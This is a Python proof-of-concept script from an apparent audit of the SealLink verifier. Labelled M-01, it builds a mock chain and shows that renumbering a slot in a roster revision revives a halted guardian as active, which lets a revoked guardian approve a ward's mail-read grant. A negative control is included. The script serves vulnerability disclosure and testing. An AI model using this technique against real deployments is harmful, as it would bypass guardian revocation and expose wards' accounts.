#!/usr/bin/env python3
"""PoC M-01 (MEDIUM): Durable `halted` Guardian Slot Resurrects as `active` Across
`0x0f` Roster Renumbering (`guardian_slot` Closure Key Includes Mutable `slot` Index).

Target: SealLink v1.0.0-draft.19 @ fe8cc226fa1f4105bb15206e7299936c70227b0c
Locations:
  - tools/seallink_verifier.py:367-368 (`_closure_subject_key`)
  - tools/seallink_verifier.py:6995, 7056, 7151-7192 (`verify_origin_and_status` `trace_slot` + `retain_active`)
  - schemas/invocation.schema.json:478-487 (`ClosureSubject` `guardian_slot`)

Exit 0 iff BOTH the resurrection exploit reproduces AND the non-renumbered negative control holds.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

import _audit_helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def make_ward_fixture() -> dict:
    ch = H.make_base_chain(tip_height=200)
    k_iss_o = H.make_kp("orig-iss-o")
    k_iss_cred = H.make_kp("orig-iss-cred")
    k_ward_o = H.make_kp("ward-o")
    k_ward_init = H.make_kp("ward-init")
    k_g1_o = H.make_kp("g1-o")
    k_g1_grant = H.make_kp("g1-grant")
    k_g1_seal = H.make_kp("g1-seal")
    k_disp = H.make_kp("disposer")
    k_arb = H.make_kp("arbiter")
    k_chal = H.make_kp("challenger")
    k_rec_disp = H.make_kp("rec-disp")
    k_rec_arb = H.make_kp("rec-arb")
    k_bind_s = H.make_kp("bind-seal")
    k_stat_s = H.make_kp("stat-seal")
    k_fund = H.make_kp("fund")

    iss_name = H.register_name(ch, "id/orig-ca", k_iss_o, {"link": {"cred": k_iss_cred["xonly"]}}, height=10)
    iss_pin = H.make_role_issuer_pin(iss_name, k_iss_cred)
    g1_pin = H.register_name(ch, "id/g1", k_g1_o, {"link": {"grant": k_g1_grant["xonly"]}}, height=12)

    both_da_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_disp["pk33"], k_arb["pk33"])}
    both_da_spk = sl.compile_script_policy(both_da_pol)[0].hex()
    rec_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_rec_disp["pk33"], k_rec_arb["pk33"])}
    rec_spk = sl.compile_script_policy(rec_pol)[0].hex()

    # Seal creation tx at h=15
    seals_txid = H.h32("ward-seals-tx")
    H.add_confirmed_tx(
        ch,
        seals_txid,
        height=15,
        inputs=[H.make_p2wpkh_input(H.h32("seed-fund"), 0, k_fund, "sf")],
        outputs={
            "0": {"script_pubkey_hex": k_bind_s["spk_hex"], "value_sat": 1000},
            "1": {"script_pubkey_hex": k_stat_s["spk_hex"], "value_sat": 1000},
            "2": {"script_pubkey_hex": rec_spk, "value_sat": 1000},
            "3": {"script_pubkey_hex": both_da_spk, "value_sat": 1000},  # roster_seal
            "4": {"script_pubkey_hex": both_da_spk, "value_sat": 1000},  # slot 1 initial_vacant
        },
    )

    maj_salt = H.h32("maj-salt")
    maj_unix = H.BASE_TIME + 10_000_000  # far in the future (still a ward!)
    g1_salt = H.h32("g1-salt")

    quorums = {
        "routine_read": {"num": 1, "den": 1, "min": 1},
        "effect_grant": {"num": 1, "den": 1, "min": 1},
        "contract_assent": {"num": 1, "den": 1, "min": 1},
        "custody_change": {"num": 1, "den": 1, "min": 1},
    }
    orig_payload = {
        "type": "seallink-origin/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "origin_class": "person",
        "issuer": iss_pin,
        "request_sha256": H.h32("orig-req"),
        "subject_initial_key": k_ward_init["xonly"],
        "binding_seal": {"txid": seals_txid, "vout": 0, "script_policy": k_bind_s["owner_pol"]},
        "status_seal": {"txid": seals_txid, "vout": 1, "script_policy": k_stat_s["owner_pol"]},
        "claims": {
            "intended_name": "id/ward",
            "intended_owner_policy": k_ward_o["owner_pol"],
            "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_unix}),
        },
        "guardian_policy": {
            "revision": 1,
            "revision_size": 1,
            "disposer_pk": k_disp["pk33"],
            "arbiter_pk": k_arb["pk33"],
            "challenger_pk": k_chal["pk33"],
            "roster_seal": {"txid": seals_txid, "vout": 3, "script_policy": both_da_pol},
            "appointment_delay_blocks": 5,
            "quorums": quorums,
            "slots": [
                {
                    "slot": 1,
                    "initial_guardian_commitment": sl.clause_commit(g1_salt, g1_pin),
                    "vacant_utxo": {"txid": seals_txid, "vout": 4},
                }
            ],
        },
        "name_recovery": {
            "mode": "dual_party_delayed",
            "disposer_pk": k_rec_disp["pk33"],
            "arbiter_pk": k_rec_arb["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"txid": seals_txid, "vout": 2, "script_policy": rec_pol},
        },
    }
    orig_env = H.sign_bip340_env(orig_payload, k_iss_cred)
    origin_id = sl.object_id(orig_payload)

    orig_txid = H.h32("ward-orig-0x09")
    op09_o = sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex()
    H.add_confirmed_tx(
        ch,
        orig_txid,
        height=20,
        inputs=[H.make_p2wpkh_input(H.h32("orig-fund"), 0, k_fund, "of")],
        outputs={"0": {"script_pubkey_hex": op09_o, "value_sat": 0}},
        opreturn_hex=op09_o,
    )

    ward_pin = H.register_name(ch, "id/ward", k_ward_o, {"link": {"origin": origin_id}}, height=25)
    nb1 = {
        "type": "seallink-name-binding/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "origin_id": origin_id,
        "seq": 1,
        "binding_mode": "initial",
        "name": "id/ward",
        "registration": ward_pin["registration"],
        "owner_policy": k_ward_o["owner_pol"],
    }
    bind_txid = H.h32("ward-bind-0x0c")
    op0c_b = sl.encode_opreturn(0x0c, sl.object_id(nb1)).hex()
    H.add_confirmed_tx(
        ch,
        bind_txid,
        height=30,
        inputs=[H.make_p2wpkh_input(seals_txid, 0, k_bind_s, "bs")],
        outputs={"0": {"script_pubkey_hex": op0c_b, "value_sat": 0}},
        opreturn_hex=op0c_b,
    )
    ch["txs"][seals_txid]["outputs"]["0"]["spent_by_txid"] = bind_txid

    # Activate Guardian G1 in Slot 1 via 0x12 at h=35
    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(k_g1_seal["pk33"], k_disp["pk33"])}
    act_spk = sl.compile_script_policy(act_pol)[0].hex()
    g1_payload = {
        "type": "seallink-guardian/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "activation_mode": "initial",
        "origin_id": origin_id,
        "issuer": iss_pin,
        "slot": 1,
        "revision": 1,
        "guardian": g1_pin,
        "prev_outpoint": {"txid": seals_txid, "vout": 4},
        "active_vout": 1,
        "active_policy": act_pol,
        "term": {"mode": "indefinite"},
    }
    g1_env = H.sign_bip340_env(g1_payload, k_iss_cred)
    g1_id = sl.object_id(g1_payload)

    # Guardian incoming assent at h=35
    h35_t = H.BASE_TIME + 35 * 600
    g1_assent = H.sign_bip340_env(
        {
            "type": "seallink-assent/1",
            "network": H.NETWORK,
            "genesis": H.GENESIS,
            "target_type": "seallink-guardian/1",
            "target_id": g1_id,
            "party_name": "id/g1",
            "issued_at": h35_t - 60,
            "expires_at": h35_t + 3600,
        },
        k_g1_grant,
    )

    g1_act_txid = H.h32("g1-act-0x12")
    op12 = sl.encode_opreturn(0x12, sl.content_addr(g1_env)).hex()
    H.add_confirmed_tx(
        ch,
        g1_act_txid,
        height=35,
        inputs=[H.make_p2wsh_branch_input(seals_txid, 4, both_da_pol, ["", H.make_der_sig("d1"), H.make_der_sig("a1")])],
        outputs={
            "0": {"script_pubkey_hex": op12, "value_sat": 0},
            "1": {"script_pubkey_hex": act_spk, "value_sat": 1000},
        },
        opreturn_hex=op12,
    )
    ch["txs"][seals_txid]["outputs"]["4"]["spent_by_txid"] = g1_act_txid
    active_op = {"txid": g1_act_txid, "vout": 1}

    ob = {
        "origin": orig_env,
        "origin_anchor_txid": orig_txid,
        "name_binding": nb1,
        "name_binding_txid": bind_txid,
        "opened_majority_unix": maj_unix,
        "majority_salt_hex": maj_salt,
        "guardian_records": [g1_env],
        "initial_guardian_disclosures": {"1": {"salt_hex": g1_salt}},
        "guardian_assents": [g1_assent],
        "roster_records": [],
    }
    return {
        "ch": ch,
        "ob": ob,
        "iss_pin": iss_pin,
        "k_iss_cred": k_iss_cred,
        "k_g1_grant": k_g1_grant,
        "k_disp": k_disp,
        "k_arb": k_arb,
        "k_chal": k_chal,
        "both_da_pol": both_da_pol,
        "both_da_spk": both_da_spk,
        "act_pol": act_pol,
        "seals_txid": seals_txid,
        "origin_id": origin_id,
        "g1_id": g1_id,
        "active_op": active_op,
    }


def make_ward_grant(origin_id: str, revision: int, slot: int, k_g1_grant: dict, ward_pin: dict) -> dict:
    k_rcpt = H.make_kp("ward-grant-rcpt")
    k_exec = H.make_kp("ward-grant-exec")
    payload = {
        "type": "seallink-grant/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "issuer": ward_pin,
        "recipient": {"mode": "key", "alg": "bip340", "key": k_rcpt["xonly"]},
        "executor": {"name": "id/exec", "key": k_exec["xonly"]},
        "capabilities": [{"action": "mail/read", "target": "acct:ward"}],
        "not_before_height": 180,
        "not_after_height": 500,
        "recent_block": H.bh(180),
        "revocation": {"mode": "window_only"},
        "guardian_context": {
            "origin_id": origin_id,
            "ward_name": "id/ward",
            "revision": revision,
            "event_class": "routine_read",
        },
    }
    dig = sl.guardian_approval_digest(payload, slot, "id/g1")
    sig = sl.schnorr_sign(dig, k_g1_grant["priv"])
    return {
        "payload": payload,
        "guardian_approvals": [
            {
                "slot": slot,
                "revision": revision,
                "guardian_name": "id/g1",
                "signatures": {
                    "policy": {"m": 1, "pks": [k_g1_grant["xonly"]]},
                    "sigs": [{"pk": k_g1_grant["xonly"], "sig": sig}],
                },
            }
        ],
    }


def add_roster_rev2(fx: dict, ch: dict, ob: dict, *, renumber_to_slot2: bool) -> None:
    """Confirm a 0x0f Revision 2 roster retaining active_op in slot 2 (renumbered) or slot 1 (control)."""
    new_vac_pol = fx["both_da_pol"]
    new_vac_spk = fx["both_da_spk"]
    slots_r2 = (
        [
            {"slot": 1, "action": "new_vacant", "new_vacant_vout": 2, "new_vacant_policy": new_vac_pol},
            {"slot": 2, "action": "retain_active", "active_outpoint": fx["active_op"], "guardian_id": fx["g1_id"]},
        ]
        if renumber_to_slot2
        else [
            {"slot": 1, "action": "retain_active", "active_outpoint": fx["active_op"], "guardian_id": fx["g1_id"]},
            {"slot": 2, "action": "new_vacant", "new_vacant_vout": 2, "new_vacant_policy": new_vac_pol},
        ]
    )
    r2_payload = {
        "type": "seallink-guardian-roster/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "origin_id": fx["origin_id"],
        "issuer": fx["iss_pin"],
        "prev_revision": 1,
        "revision": 2,
        "revision_size": 2,
        "disposer_pk": fx["k_disp"]["pk33"],
        "arbiter_pk": fx["k_arb"]["pk33"],
        "challenger_pk": fx["k_chal"]["pk33"],
        "prev_roster_outpoint": {"txid": fx["seals_txid"], "vout": 3},
        "next_roster_vout": 1,
        "next_roster_policy": new_vac_pol,
        "effective_delay_blocks": 5,
        "quorums": {
            "routine_read": {"num": 1, "den": 2, "min": 1},
            "effect_grant": {"num": 1, "den": 2, "min": 1},
            "contract_assent": {"num": 2, "den": 2, "min": 2},
            "custody_change": {"num": 2, "den": 2, "min": 2},
        },
        "slots": slots_r2,
    }
    r2_env = H.sign_bip340_env(r2_payload, fx["k_iss_cred"])
    r2_txid = H.h32(f"roster-r2-{'renum' if renumber_to_slot2 else 'same'}")
    op0f = sl.encode_opreturn(0x0f, sl.content_addr(r2_env)).hex()
    H.add_confirmed_tx(
        ch,
        r2_txid,
        height=180,  # matures at 185 <= tip_height=200
        inputs=[H.make_p2wsh_branch_input(fx["seals_txid"], 3, fx["both_da_pol"], ["", H.make_der_sig("rd"), H.make_der_sig("ra")])],
        outputs={
            "0": {"script_pubkey_hex": op0f, "value_sat": 0},
            "1": {"script_pubkey_hex": new_vac_spk, "value_sat": 1000},
            "2": {"script_pubkey_hex": new_vac_spk, "value_sat": 1000},
        },
        opreturn_hex=op0f,
    )
    ch["txs"][fx["seals_txid"]]["outputs"]["3"]["spent_by_txid"] = r2_txid
    ob["roster_records"] = [r2_env]


def main() -> int:
    fx = make_ward_fixture()
    v = H.new_verifier(
        operator_min_depth=6,
        trusted_origin_issuer_pins=[{"name": "id/orig-ca", "registration": fx["iss_pin"]["registration"]}],
    )
    j = H.new_journal("m01-halted-renumber")

    # 1. Phase 1: Observe shallow/mempool clean halt tx spending active_outpoint (slot 1 -> halted + durable SEAL_SPENT)
    ch_halt = copy.deepcopy(fx["ch"])
    halt_txid = H.h32("g1-halt-mempool")
    ch_halt["txs"][halt_txid] = {
        "confirmed_height": None,
        "in_mempool": True,
        "version": 2,
        "inputs": [H.make_p2wsh_branch_input(fx["active_op"]["txid"], fx["active_op"]["vout"], fx["act_pol"], ["", H.make_der_sig("halt")])],
        "outputs": {"0": {"script_pubkey_hex": fx["both_da_spk"], "value_sat": 1000}},
    }
    ch_halt["txs"][fx["active_op"]["txid"]]["outputs"]["1"]["spent_by_txid"] = halt_txid

    ws_halt, err_h = v.verify_origin_and_status(fx["ob"], sv.ChainView(ch_halt), journal=j)
    assert err_h is None and ws_halt is not None
    print(f"[PHASE 1] Rev 1 mempool halt observed -> slot 1 state={ws_halt['slots'][1]['state']!r}, closures={list(j.closures.keys())}")
    assert ws_halt["slots"][1]["state"] == "halted"

    # 2. Phase 2: Halt tx is evicted from mempool! Under Rev 1, durable SEAL_SPENT keeps slot 1 permanently halted!
    ws_evict, err_e = v.verify_origin_and_status(fx["ob"], sv.ChainView(fx["ch"]), journal=j)
    assert err_e is None and ws_evict is not None
    print(f"[PHASE 2] Rev 1 after halt eviction   -> slot 1 state={ws_evict['slots'][1]['state']!r}")
    assert ws_evict["slots"][1]["state"] == "halted"

    # 3. EXPLOIT (Phase 3): 0x0f Roster Revision 2 renumbers active_outpoint from slot 1 -> slot 2!
    ch_renum = copy.deepcopy(fx["ch"])
    ob_renum = copy.deepcopy(fx["ob"])
    add_roster_rev2(fx, ch_renum, ob_renum, renumber_to_slot2=True)
    ws_renum, err_r = v.verify_origin_and_status(ob_renum, sv.ChainView(ch_renum), journal=j)
    assert err_r is None and ws_renum is not None
    print(f"[EXPLOIT] Rev 2 renumbered to slot 2  -> slot 2 state={ws_renum['slots'][2]['state']!r} (RESURRECTED!)")
    assert ws_renum["slots"][2]["state"] == "active", f"Expected resurrected active state, got {ws_renum['slots'][2]}"

    # Prove revoked guardian G1 can now authorize a ward action in slot 2!
    ward_pin = {
        "name": "id/ward",
        "registration": fx["ch"]["names"]["id/ward"]["registration"],
        "owner_policy": fx["ch"]["names"]["id/ward"]["updates"][0]["owner_policy"],
    }
    grant_env = make_ward_grant(fx["origin_id"], revision=2, slot=2, k_g1_grant=fx["k_g1_grant"], ward_pin=ward_pin)
    ok_wa, code_wa, det_wa = v.verify_ward_approvals(grant_env, ws_renum, sv.ChainView(ch_renum), journal=j)
    print(f"[IMPACT]  verify_ward_approvals(revoked G1 in slot 2) -> ok={ok_wa}, code={code_wa}, details={det_wa}")
    assert ok_wa is True and code_wa is None

    # 4. NEGATIVE CONTROL: Rev 2 keeps active_outpoint in slot 1 (no renumbering) -> stays halted & GUARDIAN_INACTIVE!
    ch_same = copy.deepcopy(fx["ch"])
    ob_same = copy.deepcopy(fx["ob"])
    add_roster_rev2(fx, ch_same, ob_same, renumber_to_slot2=False)
    ws_same, err_s = v.verify_origin_and_status(ob_same, sv.ChainView(ch_same), journal=j)
    assert err_s is None and ws_same is not None
    grant_ctrl = make_ward_grant(fx["origin_id"], revision=2, slot=1, k_g1_grant=fx["k_g1_grant"], ward_pin=ward_pin)
    ok_ctrl, code_ctrl, _ = v.verify_ward_approvals(grant_ctrl, ws_same, sv.ChainView(ch_same), journal=j)
    print(f"[CONTROL] Rev 2 same slot 1           -> slot 1 state={ws_same['slots'][1]['state']!r}, ward_approvals=({ok_ctrl}, {code_ctrl})")
    assert ws_same["slots"][1]["state"] == "halted"
    assert ok_ctrl is False and code_ctrl == "GUARDIAN_INACTIVE"

    print("PASS: PoC M-01 reproduced durable halted guardian resurrection via 0x0f slot renumbering + negative control verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
